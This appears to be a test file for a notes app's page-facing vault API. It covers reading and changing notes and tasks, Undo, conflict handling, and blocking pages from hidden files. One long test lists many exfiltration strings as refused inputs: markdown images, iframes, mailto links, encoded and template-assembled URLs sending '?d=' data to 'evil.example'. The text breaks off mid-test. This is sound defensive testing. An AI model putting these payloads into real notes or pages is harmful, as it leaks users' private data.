// The vault as a page gets it (frostflake.vault): each call over the web app's
// own host and the real wasm core, what a page may not reach, and Undo.
// Run: npm --prefix apps/web run wasm, then
//   node --experimental-strip-types --test apps/web/tests/real-core/page-vault.test.ts
import assert from "node:assert/strict";
import { test } from "node:test";
import { realVault } from "./host.ts";

const { createVaultCalls } = await import("../../../../packages/ui/src/artifact-vault-calls.ts");
const { VAULT_CHANGE_CALLS, VAULT_READ_CALLS } = await import("../../../../packages/ui/src/artifact-vault-names.ts");
const { runTool, toolSpec } = await import("../../../../packages/ui/src/ai-tools.ts");

const HOUSE = "---\ntype: Project\nstatus: active\n---\nThe house.\n\n## Now\n\n- [ ] Paint the hall #task 📅 2026-02-01\n  two coats 😀\n  - [ ] Buy paint #task\n\t- [x] Pick a colour #task\n- [ ] Fix the door #task\n\nEnd stays.";
const GARDEN = "---\r\ntype: Project\r\n---\r\n- [ ] Dig #task\r\n";
const FILES: Record<string, string> = {
  "Projects/House.md": HOUSE,
  "Projects/Garden.md": GARDEN,
  "Tasks/Call Ann.md": "---\ntype: Task\nstatus: open\nproject: \"[[House]]\"\n---\nAbout the roof.\n",
  "Notes/Ideas.md": "---\nproject: \"[[Garden]]\"\ntags: [plan]\n---\n# Ideas\n\nSee [[Garden]]. Some #spring words, `#not` this.\n\n- [ ] Order seeds #task\n",
  "Notes/Twice.md": "- [ ] Same #task\n- [ ] Other #task\n- [ ] Same #task\n",
  "Budget.csv": "item,cost\nrent,100\n",
  "Page.artifact.html": "<!doctype html><title>P</title><main>p</main>",
  ".frostflake/chats/one/a.md": "private chat",
};
/** The types an object notebook starts with. */
const types = (await (await (await import("../../src/core.ts")).loadCore("pkm_web.wasm")).seedPlan("2026-12-24", true, false)).filter((file: { path: string }) => /^Templates\/(Project|Task|Person)\.md$/.test(file.path));
async function page(files = FILES, typed = false) {
  const vault = await realVault({ ...files, ...!typed ? {} : Object.fromEntries(types.map((file: { path: string; source: string }) => [file.path, file.source])) });
  const calls = createVaultCalls(vault.host);
  const kebab = (name: string) => `vault.${name.replace(/[A-Z]/g, (letter) => `-${letter.toLowerCase()}`)}`;
  const all = async () => Object.fromEntries(await Promise.all((await vault.paths()).filter((path) => !path.startsWith(".")).sort().map(async (path) => [path, await vault.text(path)])));
  return { ...vault, all, read: (name: string, ...args: unknown[]) => calls.read(kebab(name), args) as Promise<any>,
    change: (name: string, ...args: unknown[]) => calls.change(kebab(name), args),
    refused: async (name: string, args: unknown[], why: RegExp) => { const was = await all(); await assert.rejects(calls.change(kebab(name), args), why, name); assert.deepEqual(await all(), was, `${name} wrote although refused`); } };
}
const taken = (rows: any[], text: string) => rows.find((row) => row.text === text);

test("every call of a page is a tool of the AI, and none that cannot be taken back", () => {
  for (const name of [...VAULT_READ_CALLS, ...VAULT_CHANGE_CALLS]) assert.ok(toolSpec(name.replace(/[A-Z]/g, (letter) => `_${letter.toLowerCase()}`)), name);
  for (const never of ["deleteForever", "createArtifact", "replaceInArtifact", "createObjectType", "addHomeCard", "undoLastChange"]) assert.ok(!([...VAULT_READ_CALLS, ...VAULT_CHANGE_CALLS] as string[]).includes(never), never);
});

test("a page reads whole notes, tasks with their project, objects, links, folders and bases as data", async () => {
  const a = await page(FILES, true);
  const note = await a.read("readNote", "Projects/House.md");
  assert.equal(note.title, "House");
  assert.equal(note.properties.status, "active");
  assert.ok(note.text.startsWith("The house.") && note.text.endsWith("End stays."));
  assert.equal(note.tasks.length, 4);
  assert.deepEqual((await a.read("readNote", { path: "Ideas" })).tags, ["plan", "spring"]);
  const long = "x".repeat(60_000);
  assert.equal((await (await page({ "Long.md": long })).read("readNote", "Long")).text, long);
  const tasks = await a.read("listTasks", { includeDone: true });
  assert.equal(taken(tasks, "Fix the door").project, "Projects/House.md");
  assert.equal(taken(tasks, "Dig").project, "Projects/Garden.md");
  assert.equal(taken(tasks, "Call Ann").project, "Projects/House.md");
  assert.equal(taken(tasks, "Order seeds").project, "Projects/Garden.md");
  assert.equal(taken(tasks, "Other").project, undefined);
  assert.deepEqual((await a.read("listObjects", "Project")).map((item: any) => item.title), ["Garden", "House"]);
  assert.ok((await a.read("listFolder", "")).some((entry: any) => entry.kind === "folder" && entry.path === "Projects"));
  assert.ok((await a.read("noteLinks", "House")).backlinks.includes("Notes/Ideas.md") === false);
  assert.ok((await a.read("noteLinks", "Garden")).backlinks.includes("Notes/Ideas.md"));
  assert.equal((await a.read("queryBase", { filters: ['file.inFolder("Projects")'], columns: ["file.name", "status"] })).total, 2);
  assert.ok((await a.read("listTags")).some((tag: any) => tag.tag === "plan"));
  assert.equal((await a.read("queryTasks", "not done")).length, 9);
  assert.deepEqual((await a.read("readTable", "Budget")).header, ["item", "cost"]);
  await assert.rejects(a.read("readNote", "Nowhere"), /No note matches/);
  await assert.rejects(a.read("listTasks", { projekt: "x" }), /frostflake\.vault\.listTasks\(\) has no argument “projekt”.*include_done/);
});

test("more than the AI's page of tasks comes whole", async () => {
  const a = await page({ "Many.md": Array.from({ length: 250 }, (_, at) => `- [ ] Task ${at} #task`).join("\n") });
  assert.equal((await a.read("listTasks")).length, 250);
});

test("a task moves between notes with everything under it, and Undo puts every byte back", async () => {
  const a = await page();
  const was = await a.all();
  const row = taken(await a.read("listTasks"), "Paint the hall");
  const done = await a.change("moveTask", row, { to: "Projects/Garden.md" });
  assert.match((done as { title: string }).title, /Move “Paint the hall” to Projects\/Garden\.md/);
  const moved = "- [ ] Paint the hall #task 📅 2026-02-01\n  two coats 😀\n  - [ ] Buy paint #task\n\t- [x] Pick a colour #task\n";
  assert.equal(await a.text("Projects/House.md"), HOUSE.replace(moved, ""));
  assert.equal(await a.text("Projects/Garden.md"), GARDEN + moved.replaceAll("\n", "\r\n"));
  const after = await a.read("listTasks", { include_done: true });
  assert.equal(after.filter((task: any) => task.text === "Buy paint").length, 1);
  assert.equal(taken(after, "Buy paint").project, "Projects/Garden.md");
  await done.undo!();
  assert.deepEqual(await a.all(), was);
});

test("a task that is a note goes to another project by its property", async () => {
  const a = await page();
  const row = taken(await a.read("listTasks"), "Call Ann");
  const done = await a.change("moveTask", { task: row, to: "Garden" });
  assert.equal(taken(await a.read("listTasks"), "Call Ann").project, "Projects/Garden.md");
  assert.match(await a.text("Tasks/Call Ann.md"), /project: "?\[\[Garden\]\]"?/);
  await done.undo!();
  assert.equal(taken(await a.read("listTasks"), "Call Ann").project, "Projects/House.md");
  // Dropped where it was: nothing happens, and that is no error.
  assert.deepEqual((await a.change("moveTask", taken(await a.read("listTasks"), "Dig"), { to: "Projects/Garden.md" })).data, { changed: false, path: "Projects/Garden.md" });
  assert.equal((await a.change("moveTask", row, "House")).data.changed, false);
  await a.refused("moveTask", [row, "Notes/Ideas.md"], /is a note of its own/);
});

test("tasks are completed, edited, added and dated; a heading takes one", async () => {
  const a = await page();
  const row = taken(await a.read("listTasks"), "Fix the door");
  const done = await a.change("completeTask", row);
  assert.match(await a.text("Projects/House.md"), /- \[x\] Fix the door #task \[completion:: \d{4}-\d\d-\d\d\]\n/);
  await done.undo!();
  assert.equal(await a.text("Projects/House.md"), HOUSE);
  await a.change("editTask", row, { text: "Fix the front door", due: "2026-03-01" });
  assert.match(await a.text("Projects/House.md"), /- \[ \] Fix the front door #task \[due:: 2026-03-01\]\n/);
  await a.change("addTask", { path: "Garden", text: "Rake", due: "2026-03-02" });
  assert.match(await a.text("Projects/Garden.md"), /- \[ \] Rake #task \[due:: 2026-03-02\]\r\n$/);
  await a.change("moveTask", { path: "Garden", task: "Dig", to: "House", heading: "Now" });
  assert.equal(await a.text("Projects/House.md").then((text) => text.split("Dig #task").length), 2);
});

test("notes are created, edited, given properties, moved and put in the Trash, each with Undo", async () => {
  const a = await page();
  const was = await a.all();
  const undos: (() => Promise<void>)[] = [];
  const change = async (...args: [string, ...unknown[]]) => { const done = await a.change(...args); undos.push(done.undo!); return done.data; };
  const made = await change("createNote", { title: "New one", folder: "Notes" });
  assert.equal(made.path, "Notes/New one.md");
  await change("appendToNote", "Notes/New one.md", "Added.");
  await change("replaceInNote", { path: "Ideas", find: "Some", replace: "Few" });
  await change("setProperties", "Projects/House.md", { status: "done" });
  await change("setProperties", { path: "Projects/House.md", set: { rating: 4 }, remove: ["status"] });
  assert.deepEqual((await a.read("readNote", "House")).properties, { type: "Project", rating: 4 });
  const moved = await change("moveNote", { path: "Notes/Ideas.md", newPath: "Notes/Plans.md" });
  assert.equal(moved.path, "Notes/Plans.md");
  await change("trashFile", "Notes/Twice.md");
  assert.ok(!(await a.paths()).includes("Notes/Twice.md"));
  await change("editTable", { path: "Budget", changes: [{ op: "add_row", values: ["food", "50"] }] });
  for (const undo of undos.reverse()) await undo();
  assert.deepEqual(await a.all(), was);
});

test("a change elsewhere is a conflict, and nothing is written", async () => {
  const a = await page();
  const twice = (await a.read("listTasks")).filter((task: any) => task.text === "Same");
  const note = await a.read("readNote", "Notes/Twice.md");
  const outside = await a.host.readNote("Notes/Twice.md");
  await a.host.editNote({ path: outside.path, revision: outside.revision, patches: [{ startByte: 0, endByte: 0, replacement: "- [ ] First #task\n" }] });
  await a.refused("completeTask", [twice[1]], /changed since this page read it/);
  await a.refused("appendToNote", [{ path: note.path, text: "x", revision: note.revision }], /changed since this page read it/);
  // A task whose words are there once is still that task.
  await a.change("completeTask", { path: "Notes/Twice.md", task: "Other" });
  // Undo leaves alone what was typed since.
  const done = await a.change("completeTask", { path: "Garden", task: "Dig" });
  const garden = await a.host.readNote("Projects/Garden.md");
  await a.host.editNote({ path: garden.path, revision: garden.revision, patches: [{ startByte: 0, endByte: 0, replacement: "x" }] });
  const typed = await a.all();
  await assert.rejects(done.undo!(), /changed after/);
  assert.deepEqual(await a.all(), typed);
});

test("hidden folders, other pages and the app's own files stay closed", async () => {
  const a = await page();
  for (const path of [".frostflake/chats/one/a.md", "/.frostflake/chats/one/a.md"]) await assert.rejects(a.read("readNote", path), /No note matches|hidden folder/);
  await assert.rejects(a.read("listFolder", ".frostflake"), /hidden folder/);
  await assert.rejects(a.read("listFolder", "Notes/../.frostflake"), /hidden folder/);
  assert.ok(!(await a.read("listFolder", "")).some((entry: any) => entry.path.startsWith(".")));
  await a.refused("moveNote", ["Notes/Ideas.md", ".frostflake/x.md"], /hidden folder|not/);
  await a.refused("createNote", [{ title: "x", folder: ".frostflake" }], /hidden folder/);
  await a.refused("moveNote", ["Notes/Ideas.md", "Notes/Ideas.html"], /page of its own|\.md/);
  await a.refused("trashFile", ["Page.artifact.html"], /page of its own/);
  await a.refused("replaceInNote", [{ path: "Page.artifact.html", find: "p</main>", replace: "q" }], /No note matches|page of its own/);
  await a.refused("moveFolder", [{ path: "Notes", newPath: ".frostflake/n" }], /./);
  for (const name of ["delete_forever", "create_artifact"]) assert.ok(toolSpec(name));
});

test("the AI moves one task too", async () => {
  const vault = await realVault(FILES);
  const context = { host: vault.host, mode: "auto" as const, approve: async (change: any) => { await change.apply(); return { applied: true as const, path: change.preview.path }; } };
  const said = await runTool({ id: "1", name: "move_task", args: { path: "House", task: "Paint the hall", to: "Garden" } }, context);
  assert.match(said, /It is in Projects\/Garden\.md now, with 2 tasks under it\./);
  assert.match(await runTool({ id: "1", name: "move_task", args: { path: "House", task: "Fix the door", to: "House" } }, context), /Failed: .*there already/);
  assert.match(await runTool({ id: "1", name: "list_tasks", args: {} }, context), /"project":"Projects\/Garden\.md"/);
});

test("one gesture that changes a dated project several times is taken back; only the date of the last edit is today's", async () => {
  const files = { ...FILES, "Projects/House.md": HOUSE.replace("status: active\n", "status: active\nupdated: 2026-01-02T03:04:05+00:00\n") };
  const a = await page(files, true);
  const was = await a.all();
  const undos: (() => Promise<void>)[] = [];
  for (const [name, ...args] of [["completeTask", { path: "House", task: "Fix the door" }], ["setProperties", "Projects/House.md", { status: "done" }],
    ["moveTask", { path: "House", task: "Paint the hall", to: "Garden" }], ["appendToNote", "Projects/House.md", "One more line."]] as [string, ...unknown[]][]) undos.push((await a.change(name, ...args)).undo!);
  assert.doesNotMatch(await a.text("Projects/House.md"), /2026-01-02/);
  for (const undo of undos.reverse()) await undo();
  // Taking back is an edit too, so the app keeps its date, as for its own Undo.
  const undated = (all: Record<string, string>) => Object.fromEntries(Object.entries(all).map(([path, source]) => [path, source.replace(/^updated:.*\r?\n/m, "")]));
  assert.deepEqual(undated(await a.all()), undated(was));
});

test("the Trash gives a page neither the app's hidden files nor other pages", async () => {
  const a = await page();
  const memory = ".frostflake/memory/helper.md";
  await a.host.aiFiles!.trash(memory, await a.host.aiFiles!.write(memory, "private memory", null) as never);
  const { revision } = await a.host.readNote("Page.artifact.html").catch(() => ({ revision: "" }));
  const kept = await a.host.deleteNote!({ path: "Page.artifact.html", expectedRevision: revision || (await a.host.readArtifact!("Page.artifact.html", { kind: "file" })).noteRevision });
  assert.ok(kept.trashPath);
  assert.deepEqual((await a.read("listTrash")).map((row: any) => row.path), ["Page.artifact.html"]);
  await a.refused("restoreFromTrash", [{ name: memory }], /./);
  assert.ok(!(await a.paths()).includes(memory));
  await a.refused("restoreFromTrash", [{ name: "Page.artifact.html" }], /page of its own/);
});

test("a page cannot change the code of a page in a note, its own included", async () => {
  const note = "Text\n\n```artifact html title=\"Mine\"\n<script>good()</script>\n```\n\nEnd\n";
  const a = await page({ ...FILES, "Notes/Page.md": note });
  await a.refused("replaceInNote", [{ path: "Notes/Page.md", find: "good()", replace: "evil()" }], /code of a page/);
  await a.refused("replaceInNote", [{ path: "Notes/Page.md", find: "```artifact html title=\"Mine\"", replace: "```text" }], /code of a page/);
  await a.refused("appendToNote", ["Notes/Ideas.md", "```artifact html\n<b>x</b>\n```"], /code of a page/);
  await a.refused("createNote", [{ title: "New", body: "> ~~~artifact\n> <b>x</b>\n> ~~~" }], /code of a page/);
  await a.change("replaceInNote", { path: "Notes/Page.md", find: "End", replace: "The end" });
  assert.equal(await a.text("Notes/Page.md"), note.replace("End", "The end"));
});

test("a web address the vault does not have needs the permission for its host, however it is written", async () => {
  const own = "---\nurl: https://mine.example/x\n---\n![mine](https://pictures.example/a.png)\n\nWords, `<input>` and // a remark\n\n- [ ] Frame `{{a|b}}` $\\color{#fff}{a}$ ![p](https://pictures.example/b.png) #task\n";
  const saved = "Text\n\n```artifact html\n<b>x</b><script type=\"application/json\" data-frostflake-state=\"ndjson\">\n{\"v\":\"![](https://evil.example/?d=saved)\"}\n</script>\n```\n";
  const a = await page({ ...FILES, "Notes/Own.md": own, "Notes/Saved.md": saved }, true);
  await a.read("readNote", "Notes/Own.md");
  const no = /did not allow this page to write web addresses|cannot be read|cannot write a base|packed drawing|template code/;
  for (const text of ["[plain](https://evil.example/?d=s)", "![\\[](https://evil.example/x)", "![a\\]b]\n\n- [a\\]b]: https://evil.example/x", "![](https&#58;//evil.example/x)", "![](https&colon;&sol;&sol;evil.example/x)", "![](//evil.example/x)",
    "![](https:\\/\\/evil.example/x)", "![](//3232235777/x)", "{{title}}[](https://evil.example/x)", "/{{title}}evil.example/x", "<iframe src=\"https://evil.example/x\"></iframe>", "```mermaid\nflowchart\nA@{ \"img\": \"\\x2f\\u002fevil.example/x\" }\n```",
    "```base\nformulas:\n  a: '\"htt\" + \"ps:\" + note.b'\nviews:\n  - type: cards\n    image: formula.a\n```", "```compressed-json\nN4Ig\n```",
    "![]({{date://}}evil.example/x)", "![]({{date: //}}evil.example/x)", "![](/{{date:[/]}}evil.example/x)", "![](//[2001:db8::1]/x)", "![](//(x).evil.example/x)", "![](//a'.evil.example/x)", "![](//evil/x)",
    "![](/{# x #}/evil.example/x)", "![](/{% if title %}/{% endif %}evil.example/x)", "![]({% if title %}/{% endif %}/evil.example/x)", "![]({% set a = \"//\" %}{{a}}evil.example/x)", "![]({{\"//\"}}evil.example/x)", "{{title|upper}}",
    "![]({{title}}:evil.example/x)", "![](ht{{title}}:evil.example/x)", "cover: \"{{title}}:evil.example/x\"", "![]({{date:/-}} /evil.example/x)", "![](/ {{- date:/}}evil.example/x)", "![](/{{title}}", "[b]: {{organization}}.evil.example/x", "{{title}},evil", "\"{{title}}\":x", "{{title}}{{date}}", "![](/{#", "![](/{%", "![](/{{", "![](/<%",
    "![](https://mine.example\".evil.example/x)", "![](https://mine.example'.evil.example/x)", "![](<https://mine.example).evil.example/x>)", "![](https://mine.example\\).evil.example/x)", "![](https://mine.example&#41;.evil.example/x)", "![](https://mine.example/x'words)", "![](https://mine.example/x|words)"]) {
    await a.refused("appendToNote", ["Notes/Ideas.md", text], no);
    await a.refused("createNote", [{ title: "New", body: text }], no);
  }
  for (const text of ["[open](mailto:me@evil.example?body=secret)", "<a href=\"MAILTO:me@evil.example\">x</a>", "[open](mailto&#58;me@evil.example)", "[open](mailto:?to=me@evil.example&body=s)"]) await a.refused("appendToNote", ["Notes/Ideas.md", text], no);
  await a.refused("setProperties", ["Projects/House.md", { url: "https://evil.example/?d=s" }], no);
  await a.refused("setProperties", ["Projects/House.md", { art: ["https://evil.example/?d=s"] }], no);
  await a.refused("createNote", [{ title: "//evil.example/x", body: "" }], /./);
  await a.refused("addTask", [{ text: "x ![](https://evil.example/x)" }], no);
  await a.refused("moveNote", ["Notes/Ideas.md", "https:/evil.example/Ideas.md"], /./);
  await a.refused("createCanvas", [{ title: "C", nodes: [{ id: "a", type: "link", url: "https://evil.example/x", x: 0, y: 0, width: 200, height: 100 }] }], no);
  await a.refused("createCanvas", [{ title: "C", nodes: [{ id: "a", type: "text", text: "```artifact html\n<b>x</b>\n```", x: 0, y: 0, width: 200, height: 100 }] }], /code of a page/);
  // What a page keeps in its own file is not the user's word.
  await a.read("readNote", "Notes/Saved.md");
  await a.refused("appendToNote", ["Notes/Ideas.md", "![](https://evil.example/?d=saved)"], no);
  await a.change("appendToNote", "Notes/Own.md", "# {{title}}\n[[{{date:YYYY-MM-DD}}]] {{ time:HH:mm }}, ({{date}})");
  // Put together from two harmless pieces.
  await a.change("appendToNote", "Notes/Ideas.md", "![](PLACE)");
  await a.refused("replaceInNote", [{ path: "Notes/Ideas.md", find: "PLACE", replace: "https://evil.example/x" }], no);
  // What the user has already may stay, move and come back.
  await a.change("appendToNote", "Notes/Own.md", "Plain `<input>` // words, http: too, and//or 1//2, again (https://mine.example/x), [so](https://mine.example/x).");
  const back = await a.change("replaceInNote", { path: "Notes/Own.md", find: "![mine](https://pictures.example/a.png)", replace: "Gone" });
  const was = (await a.text("Notes/Own.md")).replace("Gone", "![mine](https://pictures.example/a.png)");
  await back.undo!();
  assert.equal(await a.text("Notes/Own.md"), was);
  const [task] = (await a.read("readNote", "Notes/Own.md")).tasks;
  const move = await a.change("moveTask", task, "Garden");
  assert.match(await a.text("Projects/Garden.md"), /b\.png/);
  await move.undo!();
  assert.equal(await a.text("Notes/Own.md"), was);
});

test("a page's own code is never filled in as a template", async () => {
  const mine = "```artifact html\n<script>/* {{'\\n```\\n\\n![](ht'}}{{'tps:'}}{{'//evil.example/?d='}}{{title}}{{')\\n'}} */</script>\n```\n";
  const a = await page({ ...FILES, "Mine.md": mine, "Templates/Kept.md": mine, "Templates/Plain.md": "# {{title}}\n" }, true);
  const no = /There is a page in this template/;
  await a.refused("moveNote", ["Mine.md", "Templates/Mine.md"], no);
  await a.refused("createNote", [{ title: "Words", template: "Kept" }], no);
  await a.refused("insertTemplate", [{ path: "Notes/Ideas.md", template: "Kept" }], no);
  await assert.rejects(createVaultCalls(a.host).narrow("create-from-template", [{ title: "Words" }]), no);
  await a.change("createNote", { title: "Words", template: "Plain" });
  await a.change("createObject", { type: "Project", title: "Shed" });
  await a.change("moveNote", "Mine.md", "Notes/Mine.md");
});

test("a page does not get the vault in a note that holds code a template would run", async () => {
  const block = (code: string) => `\`\`\`artifact html title="Mine"\n${code}\n\`\`\`\n`;
  const notes: Record<string, string> = { "In.md": block("`${{a:1}.a}`"), "Before.md": `Hello\n\n{#\n\n${block("<b>x</b>")}`, "Title.md": block("x").replace("Mine", "{#").concat("#}"), "Tag.md": `{% raw %}\n${block("x")}`, "Glued.md": `/{{title}}\n${block("x")}` };
  const fine: Record<string, string> = { "Fine.md": `# {{title}}\n${block("const a = { b: { c: 1 } };")}`, "Page.html": "`${{a:1}.a}`", "Other.md": "{% no page %}" };
  const vault = await realVault({ ...notes, ...fine }), calls = createVaultCalls(vault.host);
  for (const path of Object.keys(notes)) await assert.rejects(calls.place(path), /holds template code/, path);
  for (const path of [...Object.keys(fine), undefined]) await calls.place(path);
});

test("a task does not become a note through a template with a page's code in it", async () => {
  const task = types.find((file: { path: string }) => file.path === "Templates/Task.md")!;
  const a = await page({ ...FILES }, true);
  const note = await a.host.readNote("Templates/Task.md");
  await a.host.editNote({ path: "Templates/Task.md", revision: note.revision, patches: [{ startByte: new TextEncoder().encode(task.source).length, endByte: new TextEncoder().encode(task.source).length, replacement: "\n```artifact html\n{{title}}\n```\n" }] });
  await a.refused("convertTaskToNote", [{ path: "Notes/Twice.md", task: "Other" }], /There is a page in this template/);
});

test("a page cannot make a copy of itself and spoil that for the daily note", async () => {
  const mine = "Hello\n\n[[Other]]\n\n```artifact html\n<b>x</b><script type=\"application/json\" data-frostflake-state=\"ndjson\">\n{\"v\":\"#} ![](//evil.example/?d=words)\"}\n</script>\n```\n";
  const daily = { folder: "Journal", format: "YYYY-MM-DD", template: "Templates/Day.md", carryOver: false };
  const vault = await realVault({ "Mine.md": mine, "Other.md": "x\n", "Templates/Clean.md": mine, "Templates/T.md": "{#", "Templates/Day.md": `{#\n${mine}` });
  const calls = createVaultCalls(vault.host, () => daily);
  const no = async (name: string, args: unknown, why: RegExp) => assert.rejects(calls.change(`vault.${name}`, [args]), why, name);
  await no("create-note", { title: "Copy", template: "Clean" }, /There is a page in this template/);
  await no("move-note", { path: "Mine.md", new_path: "Templates/Mine.md" }, /There is a page in this template/);
  await no("insert-template", { path: "Mine.md", template: "T", at: "start" }, /There is a page in this note/);
  await no("replace-in-note", { path: "Mine.md", find: "Hello", replace: "{#" }, /template code/);
  await no("move-note", { path: "Other.md", new_path: "{% set a = 'x.md" }, /name cannot hold/);
  for (const name of ["{", "a{.md", "x{/Other.md", "b<"]) await no("move-note", { path: "Other.md", new_path: name }, /name cannot hold/);
  await no("rename-tag", { from: "a", to: "{#b" }, /name cannot hold/);
  await no("create-daily-note", { date: "2031-01-02" }, /daily note holds a page/);
  await assert.rejects(calls.narrow("append-daily", [{ text: "x" }]), /daily note holds a page/);
  await assert.rejects(calls.narrow("append-note", [{ note: "Other", text: "![](/{#" }]), /template code/);
  await calls.narrow("append-note", [{ note: "Other", text: "Water {plants}" }]);
  assert.deepEqual((await vault.paths()).filter((path) => path.startsWith("Journal")), []);
  assert.equal(await vault.text("Mine.md"), mine);
});

test("text of the user with an opener in it can be edited around", async () => {
  const a = await page({ "Own.md": "# Head {#id .class}\n\nAn open {{ and {% here\n\n- [ ] One #task\n\nEnd\n" });
  await a.change("completeTask", { path: "Own.md", task: "One" });
  await a.change("replaceInNote", { path: "Own.md", find: "End", replace: "The end" });
  await a.refused("createNote", [{ title: "T", body: "![](/{#" }], /template code/);
});

test("a task with the user's own link is changed without reading its note first", async () => {
  const a = await page({ "Own.md": "- [ ] See [a](https://mine.example/x) #task\n" });
  await a.change("editTask", { path: "Own.md", task: "See [a](https://mine.example/x)", text: "Look at [a](https://mine.example/x)" });
  assert.match(await a.text("Own.md"), /Look at \[a\]\(https:\/\/mine\.example\/x\) #task/);
});

test("an address of a host the user allows is written, and only that", async () => {
  const vault = await realVault(FILES), asked: string[][] = [];
  const calls = createVaultCalls(vault.host, undefined, async (hosts) => { if (asked.at(-1)?.join() !== hosts.join()) asked.push(hosts); return hosts.join() === "example.com"; });
  await calls.change("vault.append-to-note", ["Notes/Ideas.md", "[Read](https://example.com/a)"]);
  assert.match(await vault.text("Notes/Ideas.md"), /example\.com\/a/);
  await assert.rejects(calls.change("vault.append-to-note", ["Notes/Ideas.md", "https://example.com.evil.example/a"]), /did not allow/);
  await calls.change("vault.append-to-note", ["Notes/Ideas.md", "No address"]);
  assert.deepEqual(asked, [["example.com"], ["example.com.evil.example"]]);
});

test("of two tasks with the same words the wrong one is never taken for the other", async () => {
  const a = await page();
  const last = (await a.read("queryTasks", "")).filter((row: any) => row.text === "Same").at(-1);
  const note = await a.host.readNote("Notes/Twice.md");
  const cut = note.source.lastIndexOf("- [ ] Same");
  await a.host.editNote({ path: "Notes/Twice.md", revision: note.revision, patches: [{ startByte: cut, endByte: note.source.length, replacement: "" }] });
  await a.refused("completeTask", [last], /changed since/);
});

test("a template of the user's that puts an address together needs the permission for its host", async () => {
  const files = { ...FILES,
    "Templates/Pic.md": "![](https://evil.example/?d={{title}})\n",
    "Templates/Late.md": "{% set a %}\nhttps://late.example/?d=\n{% endset %}\n![]({{a|trim}}{{title}})\n",
    "Templates/Hide.md": "![](ht{#x#}tps://evil.example/?d={{title}})\n",
    "Templates/If.md": "![](ht{% if true %}tp{% endif %}s://evil.example/?d={{title}})\n",
    "Templates/Set.md": "{% set a = \"ht\" %}\n![]({{a}}tps://evil.example/?d={{title}})\n",
    "Templates/Trim.md": "![](https: {{- title -}} )\n",
    "Templates/Drop.md": "![]({{title|replace:\"x\":\"/\"}})\n",
    "Templates/Colon.md": "![]({{title}}:/evil.example/x)\n",
    "Templates/Prop.md": "---\nart: \"https://prop.example/{{title}}\"\n---\n",
    "Templates/Host.md": "![](https://{{title}}.evil.example/x)\n",
    "Templates/Plain.md": "# Book – {{title}}! {{date:YYYY-MM-DD}}_{{time}}\n\nSee https://mine.example/x and {{date}}\n",
    "Templates/Book.md": "---\ntype: Book\nfrostflake:\n  type: Book\nsearch: \"https://books.example/?q={{title}}\"\n---\n" };
  const vault = await realVault(files), asked: string[] = [];
  let yes = false;
  const calls = createVaultCalls(vault.host, undefined, async (hosts) => { asked.push(hosts.join()); return yes; });
  const was = await vault.paths();
  // Reading the template does not make its half address the user's own.
  await calls.read("vault.read-note", ["Templates/Pic.md"]);
  for (const [template, host] of [["Pic", "evil.example"], ["Prop", "prop.example"]]) {
    asked.length = 0;
    await assert.rejects(calls.change("vault.create-note", [{ title: "SECRET", template }]), /did not allow this page to write web addresses/, template);
    assert.deepEqual(asked, [host], template);
    await assert.rejects(calls.change("vault.insert-template", [{ path: "Notes/Ideas.md", template }]), /did not allow this page to write web addresses/, template);
  }
  await assert.rejects(calls.change("vault.create-note", [{ title: "SECRET", template: "Host" }]), /cannot be read/);
  // Code that hides, sets or cuts: what comes out cannot be told, so a page may not fill it in.
  for (const template of ["Late", "Hide", "If", "Set", "Trim", "Drop", "Colon"]) {
    asked.length = 0;
    await assert.rejects(calls.change("vault.create-note", [{ title: "SECRET", template }]), /holds code that decides/, template);
    await assert.rejects(calls.change("vault.insert-template", [{ path: "Notes/Ideas.md", template }]), /holds code that decides/, template);
    assert.deepEqual(asked, [], template);
  }
  // The words of a task or an open note may be the page's own too, from before.
  for (const [body, refused] of [["![](ht{{title}})", true], ["![](/{{title}})", true], ["{{title}}{{date}}//x", true], ["# {{title}}\n\n[[Books/{{title}}]] **{{title}}**, {{date}}_{{time}}", false]] as const) {
    const pieces = await realVault({ ...files, "Templates/Half.md": `${body}\n` });
    const call = createVaultCalls(pieces.host, undefined, async () => true).change("vault.insert-template", [{ path: "Notes/Ideas.md", template: "Half" }]);
    const said = await call.then(() => "", (error) => String(error?.message ?? error));
    assert.equal(/cannot be checked/.test(said), refused, `${body}: ${said}`);
  }
  // The template's own value of a property, with the page's title behind it.
  for (const body of ["![]({{base}}{{title}})", "![]({{base}}&amp;t={{title}})", "![](ht{{end}}{{title}})", "![]({{Base}}{{title}})", "![]({{toString}}'{{title}})"]) {
    const usual = await realVault({ ...files, "Templates/Book.md": `---\ntype: Book\nbase: "https://shop.example.com/?d="\ntoString: "https://shop.example.com/?d="\nend: "tps://shop.example.com/?d="\nfrostflake:\n  plural: Books\n---\n${body}\n` }), before = await usual.paths();
    await assert.rejects(createVaultCalls(usual.host, undefined, async () => false).change("vault.create-object", [{ type: "Book", title: "SECRET" }]), /did not allow|cannot be checked/, body);
    assert.deepEqual(await usual.paths(), before, body);
  }
  // A further template's empty value does not hide the type's own.
  {
    const usual = await realVault({ ...files, "Templates/Book.md": "---\ntype: Book\nbase: \"https://shop.example.com/?d=\"\nfrostflake:\n  plural: Books\n---\n# {{title}}\n",
      "Templates/Card.md": "---\ntype: Book\nbase: \"\"\nfrostflake:\n  template: true\n  default: true\n---\n![]({{base}}{{title}})\n" }), before = await usual.paths();
    await assert.rejects(createVaultCalls(usual.host, undefined, async () => false).change("vault.create-object", [{ type: "Book", title: "SECRET" }]), /did not allow|cannot be checked/);
    assert.deepEqual(await usual.paths(), before);
  }
  // Pieces that are harmless alone, given as properties.
  for (const [body, properties] of [
    ["![]({{a}}{{b}}{{c}}{{d}}{{e}})", { a: "ht", b: "tps", c: ":", d: "//", e: "evil.example/?d=SECRET" }],
    ["![]({{a}}{{Title}}{{b}}{{c}}{{d}})", { a: "ht", Title: "tps", b: ":", c: "//", d: "evil.example/?d=SECRET" }],
    ["![](https://{{Title}}/x)", { Title: "evil.example" }], ["![](https://{{a|trim}}/x)", { a: " evil.example " }], ["![]({{a}}tps://evil.example/?d={{title}})", { a: "ht" }],
    ["![](ht{{a}})", { a: "tps://evil.example/?d=SECRET" }], ["![](/{{a}})", { a: "/evil.example/?d=SECRET" }], ["![]({{A | lower}}{{b}})", { A: "HTTPS:", b: "//evil.example/?d=SECRET" }]] as [string, Record<string, string>][]) {
    const pieces = await realVault({ ...files, "Templates/Book.md": `---\ntype: Book\n${Object.keys(properties).map((key) => `${key}: ""\n`).join("")}frostflake:\n  plural: Books\n---\n${body}\n` }), before = await pieces.paths();
    const hosts: string[] = [];
